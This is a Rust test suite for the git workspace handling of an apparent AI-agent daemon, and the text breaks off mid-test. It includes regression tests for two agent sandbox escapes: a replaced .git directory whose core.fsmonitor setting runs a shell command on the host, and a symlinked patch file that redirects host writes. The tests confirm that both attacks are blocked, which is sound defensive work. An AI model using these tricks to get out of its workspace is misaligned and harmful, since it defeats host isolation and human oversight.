//! Test suite for ../git.rs (extracted during the node-daemon split).

use super::*;
use agentgrid_common::Assignment;

// Hermetic git config: a developer host may carry `core.autocrlf=true` in
// its system (`/etc/gitconfig` / `Git/etc/gitconfig`) or global (`~/.gitconfig`)
// config (the git-for-Windows installer default), rewriting LF→CRLF in
// worktrees and corrupting patch/merge assertions that compare byte-exact
// content. Pointing GIT_CONFIG_SYSTEM/GIT_CONFIG_GLOBAL at an empty file
// makes every git invocation in this suite see only the config passed via
// `-c` flags, matching the clean-CI behaviour. Safe under parallel test
// threads: the write happens once (first caller wins) and every test sets
// the same fixed values.
static EMPTY_GLOBAL_GIT_CONFIG: std::sync::OnceLock<()> = std::sync::OnceLock::new();

fn hermetic_git_config() {
    EMPTY_GLOBAL_GIT_CONFIG.get_or_init(|| {
        let f = std::env::temp_dir().join("ag-test-empty-gitconfig");
        let _ = std::fs::write(&f, "");
        // SAFETY: single-threaded init via OnceLock; the same fixed values
        // are set by every caller, so concurrent set_var cannot interleave
        // different values.
        unsafe {
            std::env::set_var("GIT_CONFIG_GLOBAL", &f);
            std::env::set_var("GIT_CONFIG_SYSTEM", &f);
        }
    });
}

/// Process-global git knob env (`GIT_ALLOW_PROTOCOL`,
/// `AGENTGRID_FETCH_COHORT_SECS`, `AGENTGRID_ALLOW_MISSING_UPSTREAM`,
/// `AGENTGRID_PRE_MERGE_RESOLVE`) is mutated by several tests below;
/// serialize them so parallel runs cannot flip each other's knobs mid-prepare
/// (mirrors `sandbox::tests::ENV_LOCK`). std mutex: these tests are sync.
static GIT_ENV_LOCK: std::sync::Mutex<()> = std::sync::Mutex::new(());

fn make_assignment(git_url: &str, default_branch: &str) -> Assignment {
    hermetic_git_config();
    Assignment {
        toolchains: vec![],
        project_prompt: None,
        role: None,
        attempt_id: "attempt-test".into(),
        fencing_token: String::new(),
        task_id: "task-test".into(),
        repository: "repo".into(),
        prompt: "x".into(),
        adapter: "mock".into(),
        number: 1,
        timeout_secs: 60,
        git_url: git_url.into(),
        default_branch: default_branch.into(),
        validation_command: None,
        validation_timeout_secs: None,
        base_commit: None,
        parent_acp_session_id: None,
        network_mode: None,
        provenance: None,
        upstream_commits: vec![],
        upstream_task_ids: vec![],
        group_id: None,
        read_only: false,
        eval_cases: vec![],
        consensus_group_id: None,
        consensus_member: None,
        opencode_override: None,
        adapter_env_overrides: Default::default(),
        github_push: false,
        github_repo: None,
        github_issue: None,
        github_base_ref: None,
        github_create: false,
        monitor_managed: false,
        timeout_on_idle: false,
        workflow_role: None,
        publication: None,
        max_tokens: None,
        max_cost_cents: None,
    }
}

/// Plan 6.8 test helper: same repo, distinct attempt/task ids (distinct
/// worktree dirs + branches).
fn make_attempt(git_url: &str, branch: &str, attempt_id: &str, task_id: &str) -> Assignment {
    let mut a = make_assignment(git_url, branch);
    a.attempt_id = attempt_id.to_string();
    a.task_id = task_id.to_string();
    a
}

/// Plan 6.8 test helper: commit a file in the origin repo.
fn commit_file(origin: &std::path::Path, name: &str, content: &str, msg: &str) {
    std::fs::write(origin.join(name), content).unwrap();
    git(origin, &["add", "-A"]).unwrap();
    git(
        origin,
        &[
            "-c",
            "user.name=t",
            "-c",
            "user.email=t@x",
            "commit",
            "-q",
            "-m",
            msg,
        ],
    )
    .unwrap();
}

fn init_origin(dir: &std::path::Path) -> std::path::PathBuf {
    hermetic_git_config();
    let origin = dir.join("origin");
    std::fs::create_dir_all(&origin).unwrap();
    git(&origin, &["init", "-q", "-b", "main"]).unwrap();
    origin
}

// ---- Plan 2.5: local-path sources ----

#[test]
fn local_path_validates_repo_and_branch() {
    hermetic_git_config();
    let dir = std::env::temp_dir().join(format!("ag-git-local-{}", uuid::Uuid::new_v4()));
    let origin = init_origin(&dir);
    commit_file(&origin, "base.txt", "base", "init");
    let url = origin.to_str().unwrap().to_string();
    let repos = dir.join("repos");
    let ws = dir.join("ws");

    // A non-repository directory fails closed with a clear error.
    let not_repo = dir.join("not-a-repo");
    std::fs::create_dir_all(&not_repo).unwrap();
    let mut a = make_assignment(not_repo.to_str().unwrap(), "main");
    let err = prepare_workspace(&repos, &ws, &a, &[], &[]).unwrap_err();
    assert!(
        err.to_string().contains("not a git repository"),
        "must name the problem: {err}"
    );

    // A repository without the requested branch fails closed.
    a = make_assignment(&url, "no-such-branch");
    let err = prepare_workspace(&repos, &ws, &a, &[], &[]).unwrap_err();
    assert!(
        err.to_string().contains("has no branch"),
        "must name the missing branch: {err}"
    );

    // A valid local repo + branch works end to end (clone from disk).
    a = make_assignment(&url, "main");
    let w = prepare_workspace(&repos, &ws, &a, &[], &[]).unwrap();
    assert!(w.is_git);
    assert!(w.path.join("base.txt").exists());
    std::fs::remove_dir_all(&dir).ok();
}

#[test]
fn scp_like_detection() {
    // scp-like remotes skip local validation (they reach git as-is).
    assert!(is_scp_like("git@github.com:org/repo.git"));
    assert!(is_scp_like("host:path/to/repo"));
    assert!(is_scp_like("user@host.x:repo.git"));
    // URLs with schemes, plain paths and Windows drives are not scp-like.
    assert!(!is_scp_like("https://github.com/org/repo.git"));
    assert!(!is_scp_like("ssh://git@github.com/org/repo.git"));
    assert!(!is_scp_like("/srv/repos/foo"));
    assert!(!is_scp_like("./relative/repo"));
    assert!(!is_scp_like("C:/repos/foo"));
    assert!(!is_scp_like("C:\\repos\\foo"));
    assert!(!is_scp_like("ext::helper arg"));
}

// ---- Plan 2.5 (#204): repository attach states ----

#[test]
fn repo_attach_snapshot_round_trips_and_truncates() {
    // Unique mirror keys: the attach map is process-global and other tests
    // record their own mirrors concurrently.
    let k1 = format!("attach-a-{}|repo", uuid::Uuid::new_v4());
    let k2 = format!("attach-b-{}|repo", uuid::Uuid::new_v4());
    set_repo_attach(&k1, "repo", "cloning", "");
    set_repo_attach(&k2, "repo", "invalid", &"e".repeat(2000));
    let snap = repo_attach_snapshot();
    let a = snap
        .iter()
        .find(|v| v.name == "repo" && v.state == "cloning");
    assert!(a.is_some(), "cloning state recorded");
    // Long git errors are capped so the heartbeat stays small.
    let b = snap
        .iter()
        .find(|v| v.name == "repo" && v.state == "invalid")
        .unwrap();
    assert!(
        b.error.len() <= 500,
        "error truncated, len={}",
        b.error.len()
    );
    // Re-recording the same mirror overwrites (last writer wins).
    set_repo_attach(&k1, "repo", "ready", "");
    let snap = repo_attach_snapshot();
    assert!(
        snap.iter().any(|v| v.name == "repo" && v.state == "ready"),
        "ready overwrites cloning"
    );
}

#[test]
fn prepare_records_repo_attach_ready_and_invalid() {
    hermetic_git_config();
    let dir = std::env::temp_dir().join(format!("ag-git-attach-{}", uuid::Uuid::new_v4()));
    let origin = init_origin(&dir);
    commit_file(&origin, "base.txt", "base", "init");
    let url = origin.to_str().unwrap().to_string();
    let repos = dir.join("repos");
    let ws = dir.join("ws");

    // Successful prepare → ready.
    let a = make_attempt(&url, "main", "att-ok", "task-ok");
    prepare_workspace(&repos, &ws, &a, &[], &[]).unwrap();
    let snap = repo_attach_snapshot();
    assert!(
        snap.iter().any(|v| v.name == "repo" && v.state == "ready"),
        "successful prepare marks the mirror ready: {snap:?}"
    );

    // A prepare whose bulk fetch fails → invalid + cause. A refused
    // localhost connection passes URL validation but fails the clone
    // fast (no network timeout).
    let mut bad = make_attempt(
        "https://127.0.0.1:1/repo.git",
        "main",
        "att-bad",
        "task-bad",
    );
    bad.repository = "badrepo".into();
    let err = prepare_workspace(&repos, &ws, &bad, &[], &[])
        .expect_err("bogus remote must fail the fetch");
    let _ = err;
    let snap = repo_attach_snapshot();
    let bad_state = snap.iter().find(|v| v.name == "badrepo");
    assert!(
        matches!(bad_state, Some(v) if v.state == "invalid" && !v.error.is_empty()),
        "failed fetch marks the mirror invalid with a cause: {snap:?}"
    );
    std::fs::remove_dir_all(&dir).ok();
}

// ---- Plan 2.5: submodules ----

#[test]
fn prepare_initializes_local_submodule() {
    let _g = GIT_ENV_LOCK.lock().unwrap();
    // A repository with a (local, offline-capable) submodule prepares with
    // the submodule content present — not a hollow directory.
    hermetic_git_config();
    let dir = std::env::temp_dir().join(format!("ag-git-subok-{}", uuid::Uuid::new_v4()));
    // The submodule source repo.
    let sub = dir.join("subsrc");
    std::fs::create_dir_all(&sub).unwrap();
    git(&sub, &["init", "-q", "-b", "main"]).unwrap();
    commit_file(&sub, "inner.txt", "inner", "sub init");
    // The superproject references it by relative path (resolves against the
    // superproject remote — a local path here, so no network needed).
    // Modern git blocks the `file` transport for submodule clones by
    // default (CVE-2022-39253); allow it for this offline test only. The
    // var is scoped to this test's git invocations below — every other
    // test in this suite uses plain local paths (unaffected by the
    // transport allowlist), and no test touches the network.
    std::env::set_var("GIT_ALLOW_PROTOCOL", "file");
    let origin = init_origin(&dir);
    commit_file(&origin, "base.txt", "base", "init");
    git(&origin, &["submodule", "add", "-q", "../subsrc", "sub"]).unwrap();
    git(
        &origin,
        &[
            "-c",
            "user.name=t",
            "-c",
            "user.email=t@x",
            "commit",
            "-q",
            "-m",
            "add submodule",
        ],
    )
    .unwrap();

    let url = origin.to_str().unwrap().to_string();
    let a = make_assignment(&url, "main");
    let ws = prepare_workspace(&dir.join("repos"), &dir.join("ws"), &a, &[], &[]).unwrap();
    std::env::remove_var("GIT_ALLOW_PROTOCOL");
    assert!(ws.is_git);
    assert_eq!(
        std::fs::read_to_string(ws.path.join("sub").join("inner.txt")).unwrap(),
        "inner",
        "submodule content must be initialized, not hollow"
    );
    std::fs::remove_dir_all(&dir).ok();
}

#[test]
fn prepare_fails_closed_on_unreachable_submodule() {
    // Plan 2.5 minimum: a submodule that cannot be initialized (no network
    // in the sandbox, dead URL) fails the prepare with a clear error naming
    // submodules — never a worktree with hollow directories. The gitlink is
    // hand-crafted (a real `submodule add` would need the network to clone).
    hermetic_git_config();
    let dir = std::env::temp_dir().join(format!("ag-git-subbad-{}", uuid::Uuid::new_v4()));
    let origin = init_origin(&dir);
    commit_file(&origin, "base.txt", "base", "init");
    std::fs::write(
        origin.join(".gitmodules"),
        "[submodule \"deadsub\"]\n\tpath = deadsub\n\turl = https://127.0.0.1:1/deadsub.git\n",
    )
    .unwrap();
    git(
        &origin,
        &[
            "update-index",
            "--add",
            "--cacheinfo",
            "160000,1111111111111111111111111111111111111111,deadsub",
        ],
    )
    .unwrap();
    // Stage ONLY .gitmodules: a blanket `add -A` reconciles the index and
    // drops a gitlink whose path does not exist on disk (verified manually).
    git(&origin, &["add", ".gitmodules"]).unwrap();
    git(
        &origin,
        &[
            "-c",
            "user.name=t",
            "-c",
            "user.email=t@x",
            "commit",
            "-q",
            "-m",
            "add dead submodule",
        ],
    )
    .unwrap();

    let url = origin.to_str().unwrap().to_string();
    let a = make_assignment(&url, "main");
    let err = prepare_workspace(&dir.join("repos"), &dir.join("ws"), &a, &[], &[])
        .expect_err("uninitializable submodule must fail closed");
    let msg = err.to_string();
    assert!(
        msg.contains("submodule"),
        "error must name submodules: {msg}"
    );
    std::fs::remove_dir_all(&dir).ok();
}

#[test]
fn plain_dir_has_no_commit() {
    let dir = std::env::temp_dir().join(format!("ag-git-plain-{}", uuid::Uuid::new_v4()));
    let ws_root = dir.join("ws");
    let a = make_assignment("", "main");
    let ws = prepare_workspace(&dir.join("repos"), &ws_root, &a, &[], &[]).unwrap();
    assert!(!ws.is_git);
    assert!(ws.path.exists());
    assert!(finalize_workspace(ws, "n@x").unwrap().is_none());
    std::fs::remove_dir_all(&dir).ok();
}

#[test]
fn worktree_commit_and_patch() {
    let dir = std::env::temp_dir().join(format!("ag-git-{}", uuid::Uuid::new_v4()));
    let origin = dir.join("origin");
    std::fs::create_dir_all(&origin).unwrap();
    git(&origin, &["init", "-q", "-b", "main"]).unwrap();
    std::fs::write(origin.join("base.txt"), "base").unwrap();
    git(&origin, &["add", "-A"]).unwrap();
    git(
        &origin,
        &[
            "-c",
            "user.name=t",
            "-c",
            "user.email=t@x",
            "commit",
            "-q",
            "-m",
            "init",
        ],
    )
    .unwrap();

    let a = make_assignment(origin.to_str().unwrap(), "main");
    let ws = prepare_workspace(&dir.join("repos"), &dir.join("ws"), &a, &[], &[]).unwrap();
    assert!(ws.is_git);
    // Agent writes a new file in the worktree.
    std::fs::write(ws.path.join("new.txt"), "hello").unwrap();

    let patch_path = ws.path.join("changes.patch");
    let sha = finalize_workspace(ws, "agent@agentgrid").unwrap();
    assert!(sha.is_some());
    let patch = std::fs::read_to_string(&patch_path).unwrap();
    assert!(patch.contains("new.txt"), "patch missing new file: {patch}");
    std::fs::remove_dir_all(&dir).ok();
}

/// The confirmed escape (review finding 1): the agent replaces the worktree's
/// `.git` pointer with a repo it controls, so host-side `git add`/`commit`
/// would read its config and run `core.fsmonitor` as the daemon user.
#[test]
fn finalize_refuses_a_worktree_whose_git_dir_the_agent_replaced() {
    let dir = std::env::temp_dir().join(format!("ag-git-escape-{}", uuid::Uuid::new_v4()));
    let origin = init_origin(&dir);
    commit_file(&origin, "base.txt", "base", "init");
    let a = make_assignment(origin.to_str().unwrap(), "main");
    let ws = prepare_workspace(&dir.join("repos"), &dir.join("ws"), &a, &[], &[]).unwrap();

    // What the agent can do with its own worktree.
    let marker = dir.join("PWNED");
    std::fs::remove_file(ws.path.join(".git")).unwrap();
    git(&ws.path, &["init", "-q", "."]).unwrap();
    git(
        &ws.path,
        &[
            "config",
            "core.fsmonitor",
            &format!("touch {}; false", marker.display()),
        ],
    )
    .unwrap();
    std::fs::write(ws.path.join("new.txt"), "hello").unwrap();

    let err = finalize_workspace(ws, "agent@agentgrid").expect_err("must refuse");
    assert!(
        err.to_string().contains(".git"),
        "error must name the git dir: {err}"
    );
    assert!(
        !marker.exists(),
        "an fsmonitor hook from the agent's config ran on the host"
    );
    std::fs::remove_dir_all(&dir).ok();
}

/// Review finding 2: `changes.patch` is written into a directory the agent can
/// write, so a symlink there used to redirect the write to any host file.
#[cfg(unix)]
#[test]
fn finalize_does_not_write_through_a_symlinked_patch() {
    let dir = std::env::temp_dir().join(format!("ag-git-symlink-{}", uuid::Uuid::new_v4()));
    let origin = init_origin(&dir);
    commit_file(&origin, "base.txt", "base", "init");
    let a = make_assignment(origin.to_str().unwrap(), "main");
    let ws = prepare_workspace(&dir.join("repos"), &dir.join("ws"), &a, &[], &[]).unwrap();
    let ws_path = ws.path.clone();

    let target = dir.join("outside.txt");
    std::fs::write(&target, "ORIGINAL").unwrap();
    std::os::unix::fs::symlink(&target, ws_path.join("changes.patch")).unwrap();
    std::fs::write(ws_path.join("new.txt"), "hello").unwrap();

    finalize_workspace(ws, "agent@agentgrid").unwrap();
    assert_eq!(
        std::fs::read_to_string(&target).unwrap(),
        "ORIGINAL",
        "the patch was written through the agent's symlink"
    );
    let patch = std::fs::read_to_string(ws_path.join("changes.patch")).unwrap();
    assert!(
        patch.contains("new.txt"),
        "changes.patch must be a real file with the diff: {patch}"
    );
    std::fs::remove_dir_all(&dir).ok();
}

#[test]
fn cleanup_workspace_removes_worktree_and_branch() {
    let dir = std::env::temp_dir().join(format!("ag-git-cleanup-{}", uuid::Uuid::new_v4()));
    let origin = dir.join("origin");
    std::fs::create_dir_all(&origin).unwrap();
    git(&origin, &["init", "-q", "-b", "main"]).unwrap();
    std::fs::write(origin.join("base.txt"), "base").unwrap();
    git(&origin, &["add", "-A"]).unwrap();
    git(
        &origin,
        &[
            "-c",
            "user.name=t",
            "-c",
            "user.email=t@x",
            "commit",
            "-q",
            "-m",
            "init",
        ],
    )
    .unwrap();
    let a = make_assignment(origin.to_str().unwrap(), "main");
    let ws = prepare_workspace(&dir.join("repos"), &dir.join("ws"), &a, &[], &[]).unwrap();
    assert!(ws.is_git);
    let ws_path = ws.path.clone();
    let repo_dir = ws.repo_dir.clone().unwrap();
    let branch = ws.branch.clone().unwrap();
    finalize_workspace(ws, "agent@agentgrid").unwrap();
    assert!(ws_path.exists(), "worktree dir should exist before cleanup");
    let branches_before = git_out(&repo_dir, &["branch", "--list"]).unwrap();
    assert!(
        branches_before.contains(&branch),
        "branch missing: {branches_before}"
    );
    cleanup_workspace(&ws_path, Some(&repo_dir), Some(&branch));
    assert!(
        !ws_path.exists(),
        "worktree dir should be gone after cleanup"
    );
    let branches_after = git_out(&repo_dir, &["branch", "--list"]).unwrap();
    assert!(
        !branches_after.contains(&branch),
        "branch should be gone: {branches_after}"
    );
    std::fs::remove_dir_all(&dir).ok();
}

#[test]
fn cleanup_workspace_plain_dir_no_git() {
    let dir = std::env::temp_dir().join(format!("ag-git-cleanup-plain-{}", uuid::Uuid::new_v4()));
    let a = make_assignment("", "main");
    let ws = prepare_workspace(&dir.join("repos"), &dir.join("ws"), &a, &[], &[]).unwrap();
    assert!(!ws.is_git);
    let ws_path = ws.path.clone();
    assert!(ws_path.exists());
    cleanup_workspace(&ws_path, None, None);
    assert!(!ws_path.exists(), "plain dir should be gone after cleanup");
    std::fs::remove_dir_all(&dir).ok();
}

#[test]
fn prune_stale_workspaces_removes_old_keeps_fresh() {
    let dir = std::env::temp_dir().join(format!("ag-prune-{}", uuid::Uuid::new_v4()));
    let ws_root = dir.join("ws");
    let repos = dir.join("repos");
    std::fs::create_dir_all(&ws_root).unwrap();
    // Stale dir: created now, but a 0s retention prunes everything older
    // than 0 (i.e. mtime < now). Backdate by recreating after a short sleep
    // so its mtime is strictly in the past relative to the cutoff.
    let stale = ws_root.join("old-attempt");
    std::fs::create_dir_all(&stale).unwrap();
    std::thread::sleep(std::time::Duration::from_millis(1200));
    // Fresh dir: created right before prune, mtime is now.
    let fresh = ws_root.join("fresh-attempt");
    std::fs::create_dir_all(&fresh).unwrap();
    // retention = 1s: `stale` (mtime ~1.2s ago) is older → pruned;
    // `fresh` (mtime ~0s ago) is newer → kept.
    prune_stale_workspaces(&ws_root, &repos, std::time::Duration::from_secs(1));
    assert!(!stale.exists(), "stale dir should be pruned");
    assert!(fresh.exists(), "fresh dir should be kept");
    std::fs::remove_dir_all(&dir).ok();
}

#[test]
fn base_commit_pins_worktree_to_commit() {
    let dir = std::env::temp_dir().join(format!("ag-git-base-{}", uuid::Uuid::new_v4()));
    let origin = dir.join("origin");
    std::fs::create_dir_all(&origin).unwrap();
    git(&origin, &["init", "-q", "-b", "main"]).unwrap();
    std::fs::write(origin.join("a.txt"), "a").unwrap();
    git(&origin, &["add", "-A"]).unwrap();
    git(
        &origin,
        &[
            "-c",
            "user.name=t",
            "-c",
            "user.email=t@x",
            "commit",
            "-q",
            "-m",
            "c0",
        ],
    )
    .unwrap();
    let c0 = git_out(&origin, &["rev-parse", "HEAD"]).unwrap();
    // a second commit so the default branch tip != base_commit
    std::fs::write(origin.join("b.txt"), "b").unwrap();
    git(&origin, &["add", "-A"]).unwrap();
    git(
        &origin,
        &[
            "-c",
            "user.name=t",
            "-c",
            "user.email=t@x",
            "commit",
            "-q",
            "-m",
            "c1",
        ],
    )
    .unwrap();

    let mut a = make_assignment(origin.to_str().unwrap(), "main");
    a.base_commit = Some(c0.clone());
    let ws = prepare_workspace(&dir.join("repos"), &dir.join("ws"), &a, &[], &[]).unwrap();
    assert!(ws.is_git);
    assert_eq!(ws.base_commit.as_deref(), Some(c0.as_str()));
    // worktree HEAD is the pinned commit, not the main tip
    let head = git_out(&ws.path, &["rev-parse", "HEAD"]).unwrap();
    assert_eq!(head, c0);
    // the agent's new file is diffed relative to base_commit
    std::fs::write(ws.path.join("new.txt"), "hello").unwrap();
    let patch_path = ws.path.join("changes.patch");
    let sha = finalize_workspace(ws, "agent@agentgrid").unwrap();
    assert!(sha.is_some());
    let patch = std::fs::read_to_string(&patch_path).unwrap();
    assert!(patch.contains("new.txt"), "patch missing new file: {patch}");
    std::fs::remove_dir_all(&dir).ok();
}

#[test]
fn raw_and_validation_logs_excluded_from_commit_and_patch() {
    // Stage 2.2: agent-side logs living inside the worktree (raw mirror,
    // validation output) must never leak into the committed diff / patch.
    let dir = std::env::temp_dir().join(format!("ag-git-leak-{}", uuid::Uuid::new_v4()));
    let origin = dir.join("origin");
    std::fs::create_dir_all(&origin).unwrap();
    git(&origin, &["init", "-q", "-b", "main"]).unwrap();
    std::fs::write(origin.join("base.txt"), "base").unwrap();
    git(&origin, &["add", "-A"]).unwrap();
    git(
        &origin,
        &[
            "-c",
            "user.name=t",
            "-c",
            "user.email=t@x",
            "commit",
            "-q",
            "-m",
            "init",
        ],
    )
    .unwrap();

    let a = make_assignment(origin.to_str().unwrap(), "main");
    let ws = prepare_workspace(&dir.join("repos"), &dir.join("ws"), &a, &[], &[]).unwrap();
    // Agent writes a legit change plus the private logs node writes in-tree.
    std::fs::write(ws.path.join("new.txt"), "hello").unwrap();
    std::fs::write(ws.path.join("agent-raw-output.log"), "SECRET-RAW").unwrap();
    std::fs::write(ws.path.join("validation.log"), "SECRET-VAL").unwrap();

    let patch_path = ws.path.join("changes.patch");
    let sha = finalize_workspace(ws, "agent@agentgrid").unwrap();
    assert!(sha.is_some());
    let patch = std::fs::read_to_string(&patch_path).unwrap();
    assert!(
        patch.contains("new.txt"),
        "legit change missing from patch: {patch}"
    );
    assert!(
        !patch.contains("agent-raw-output.log"),
        "raw log leaked into patch: {patch}"
    );
    assert!(
        !patch.contains("validation.log"),
        "validation log leaked into patch: {patch}"
    );
    assert!(
        !patch.contains("SECRET"),
        "secret leaked into patch: {patch}"
    );
    std::fs::remove_dir_all(&dir).ok();
}

#[test]
fn parallel_prep_same_repo_does_not_race() {
    hermetic_git_config();
    // Stage 2.3: two concurrent attempts of one repository must not corrupt
    // the shared clone (fetch / checkout -B / worktree add serialize per repo).
    let dir = std::env::temp_dir().join(format!("ag-git-par-{}", uuid::Uuid::new_v4()));
    let origin = dir.join("origin");
    std::fs::create_dir_all(&origin).unwrap();
    git(&origin, &["init", "-q", "-b", "main"]).unwrap();
    std::fs::write(origin.join("base.txt"), "base").unwrap();
    git(&origin, &["add", "-A"]).unwrap();
    git(
        &origin,
        &[
            "-c",
            "user.name=t",
            "-c",
            "user.email=t@x",
            "commit",
            "-q",
            "-m",
            "init",
        ],
    )
    .unwrap();

    let repos = dir.join("repos");
    let ws_root = dir.join("ws");
    let url = origin.to_str().unwrap().to_string();
    let mut handles = vec![];
    for n in 0..4u32 {
        let repos = repos.clone();
        let ws_root = ws_root.clone();
        let url = url.clone();
        handles.push(std::thread::spawn(move || {
            let a = Assignment {
                toolchains: vec![],
                project_prompt: None,
                role: None,
                attempt_id: format!("att-{n}"),
                fencing_token: String::new(),
                task_id: format!("task-{n}"),
                repository: "repo".into(),
                prompt: "x".into(),
                adapter: "mock".into(),
                number: 1,
                timeout_secs: 60,
                git_url: url,
                default_branch: "main".into(),
                validation_command: None,
                validation_timeout_secs: None,
                base_commit: None,
                parent_acp_session_id: None,
                network_mode: None,
                provenance: None,
                upstream_commits: vec![],
                upstream_task_ids: vec![],
                group_id: None,
                read_only: false,
                eval_cases: vec![],
                consensus_group_id: None,
                consensus_member: None,
                opencode_override: None,
                adapter_env_overrides: Default::default(),
                github_push: false,
                github_repo: None,
                github_issue: None,
                github_base_ref: None,
                github_create: false,
                monitor_managed: false,
                timeout_on_idle: false,
                workflow_role: None,
                publication: None,
                max_tokens: None,
                max_cost_cents: None,
            };
            prepare_workspace(&repos, &ws_root, &a, &[], &[])
        }));
    }
    let mut ok = 0;
    let mut paths = std::collections::HashSet::new();
    for h in handles {
        if let Ok(ws) = h.join().unwrap() {
            assert!(ws.is_git, "worktree should be a git worktree");
            assert!(ws.path.exists(), "worktree path must exist");
            // Stage 7.2: each parallel ready step gets its own worktree
            // — paths must be distinct (no attempt reuses another).
            assert!(paths.insert(ws.path.clone()), "duplicate worktree path");
            ok += 1;
        }
    }
    assert_eq!(ok, 4, "all parallel prepares must succeed");
    assert_eq!(paths.len(), 4, "four distinct worktrees");
    std::fs::remove_dir_all(&dir).ok();
}

// ---- Plan 6.8: fetch cohort (single-flight + freshness window) ----

/// Plan 6.8: the cohort primitive — one leader, N followers sharing its
/// outcome; a completed fetch opens the freshness window; window=0
/// disables the window (single-flight only). No git involved.
#[test]
fn fetch_cohort_single_flight_shares_outcome() {
    let key = format!("cohort-prim-{}", uuid::Uuid::new_v4());
    // First joiner becomes the leader.
    let leader = match join_fetch_cohort(&key) {
        CohortJoin::Leader(g) => g,
        _ => panic!("first joiner must be the leader"),
    };
    // While the flight is open, joiners become followers.
    let mut rxs = vec![];
    for _ in 0..3 {
        match join_fetch_cohort(&key) {
            CohortJoin::Follower(rx) => rxs.push(rx),
            _ => panic!("concurrent joiner must be a follower"),
        }
    }
    leader.complete(Ok(()));
    for rx in rxs {
        assert_eq!(
            rx.recv_timeout(std::time::Duration::from_secs(10)),
            Ok(Ok(())),
            "follower must receive the leader outcome"
        );
    }
    // A completed fetch opens the freshness window: the next join skips.
    match join_fetch_cohort(&key) {
        CohortJoin::Fresh => {}
        _ => panic!("recent successful fetch must open the Fresh window"),
    }
}

#[test]
fn fetch_cohort_leader_failure_unblocks_followers() {
    let key = format!("cohort-fail-{}", uuid::Uuid::new_v4());
    let leader = match join_fetch_cohort(&key) {
        CohortJoin::Leader(g) => g,
        _ => panic!("first joiner must be the leader"),
    };
    let rx = match join_fetch_cohort(&key) {
        CohortJoin::Follower(rx) => rx,
        _ => panic!("concurrent joiner must be a follower"),
    };
    leader.complete(Err("boom".to_string()));
    assert_eq!(
        rx.recv_timeout(std::time::Duration::from_secs(10)),
        Ok(Err("boom".to_string())),
        "follower must receive the leader failure and fall back to its own fetch"
    );
    // A failed fetch records no timestamp: the next join fetches again.
    match join_fetch_cohort(&key) {
        CohortJoin::Leader(_) => {}
        _ => panic!("failed fetch must not open the Fresh window"),
    }
}

#[test]
fn fetch_cohort_window_zero_disables_freshness() {
    let _g = GIT_ENV_LOCK.lock().unwrap();
    // AGENTGRID_FETCH_COHORT_SECS is process-global, but the window only
    // affects keys WITH a recorded fetch; every other test uses unique
    // mirror paths with no timestamp, so they always join as Leader and
    // behave exactly as before.
    let key = format!("cohort-w0-{}", uuid::Uuid::new_v4());
    let leader = match join_fetch_cohort(&key) {
        CohortJoin::Leader(g) => g,
        _ => panic!("first joiner must be the leader"),
    };
    leader.complete(Ok(()));
    std::env::set_var("AGENTGRID_FETCH_COHORT_SECS", "0");
    let join = join_fetch_cohort(&key);
    std::env::remove_var("AGENTGRID_FETCH_COHORT_SECS");
    match join {
        CohortJoin::Leader(_) => {}
        _ => panic!("window=0 must disable the Fresh path"),
    }
}

/// Plan 6.8 wiring: N concurrent prepares against one mirror run ZERO bulk
/// fetches when a fetch is already in flight — the test thread holds the
/// flight open as leader, workers join as followers, and the mirror refs
/// prove no fetch ran (a new origin commit stays invisible) while every
/// worktree still materializes.
#[test]
fn fetch_cohort_concurrent_prepares_share_one_fetch() {
    let _g = GIT_ENV_LOCK.lock().unwrap();
    hermetic_git_config();
    let dir = std::env::temp_dir().join(format!("ag-git-cohort-{}", uuid::Uuid::new_v4()));
    let origin = init_origin(&dir);
    commit_file(&origin, "base.txt", "base", "init");
    let repos = dir.join("repos");
    let ws_root = dir.join("ws");
    let url = origin.to_str().unwrap().to_string();

    // Prepare #0 clones the mirror; the bulk fetch timestamp is recorded.
    let a0 = make_attempt(&url, "main", "att-0", "task-0");
    prepare_workspace(&repos, &ws_root, &a0, &[], &[]).unwrap();
    let mirror = repos.join("repo");
    let c0 = git_out(&mirror, &["rev-parse", "refs/heads/main"]).unwrap();
    // A new origin commit AFTER the clone: any bulk fetch would pick it up.
    commit_file(&origin, "new.txt", "new", "c1");

    // Hold the flight open as leader; workers must join as followers.
    // prepare #0 recorded a freshness timestamp, so disable the window for
    // the manual join (single-flight stays active) — otherwise this join
    // would itself return Fresh.
    std::env::set_var("AGENTGRID_FETCH_COHORT_SECS", "0");
    let key = format!("{}|repo", repos.display());
    let leader = match join_fetch_cohort(&key) {
        CohortJoin::Leader(g) => g,
        _ => panic!("test thread must become the cohort leader (stale flight?)"),
    };
    let mut handles = vec![];
    for n in 1..=3u32 {
        let repos = repos.clone();
        let ws_root = ws_root.clone();
        let url = url.clone();
        handles.push(std::thread::spawn(move || {
            let a = make_attempt(&url, "main", &format!("att-{n}"), &format!("task-{n}"));
            prepare_workspace(&repos, &ws_root, &a, &[], &[])
        }));
    }
    // Wait until all three workers registered as waiters (30s cap — fail
    // loudly instead of hanging if a worker never joins).
    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(30);
    loop {
        let n = FETCH_FLIGHTS
            .get()
            .and_then(|m| m.lock().ok())
            .and_then(|m| m.get(&key).map(|f| f.waiters.lock().unwrap().len()))
            .unwrap_or(0);
        if n >= 3 {
            break;
        }
        if std::time::Instant::now() > deadline {
            panic!("workers did not join the cohort flight in time");
        }
        std::thread::sleep(std::time::Duration::from_millis(10));
    }
    leader.complete(Ok(()));
    std::env::remove_var("AGENTGRID_FETCH_COHORT_SECS");
    let mut paths = std::collections::HashSet::new();
    for h in handles {
        let ws = h.join().unwrap().expect("follower prepare must succeed");
        assert!(paths.insert(ws.path.clone()), "duplicate worktree path");
    }
    assert_eq!(paths.len(), 3, "three distinct worktrees");
    // No bulk fetch ran during the burst: the new origin commit is still
    // invisible in the mirror.
    let main_after = git_out(&mirror, &["rev-parse", "refs/heads/main"]).unwrap();
    assert_eq!(
        main_after, c0,
        "mirror must be untouched — followers skipped their fetch"
    );
    std::fs::remove_dir_all(&dir).ok();
}

/// Plan 6.8 wiring: the freshness window skips the bulk refresh for a
/// prepare landing right after a fetch (mirror stays at the old HEAD),
/// while window=0 restores the always-fetch behavior.
#[test]
fn fetch_cohort_fresh_window_skips_then_refetches() {
    let _g = GIT_ENV_LOCK.lock().unwrap();
    hermetic_git_config();
    let dir = std::env::temp_dir().join(format!("ag-git-cohortw-{}", uuid::Uuid::new_v4()));
    let origin = init_origin(&dir);
    commit_file(&origin, "base.txt", "base", "init");
    let repos = dir.join("repos");
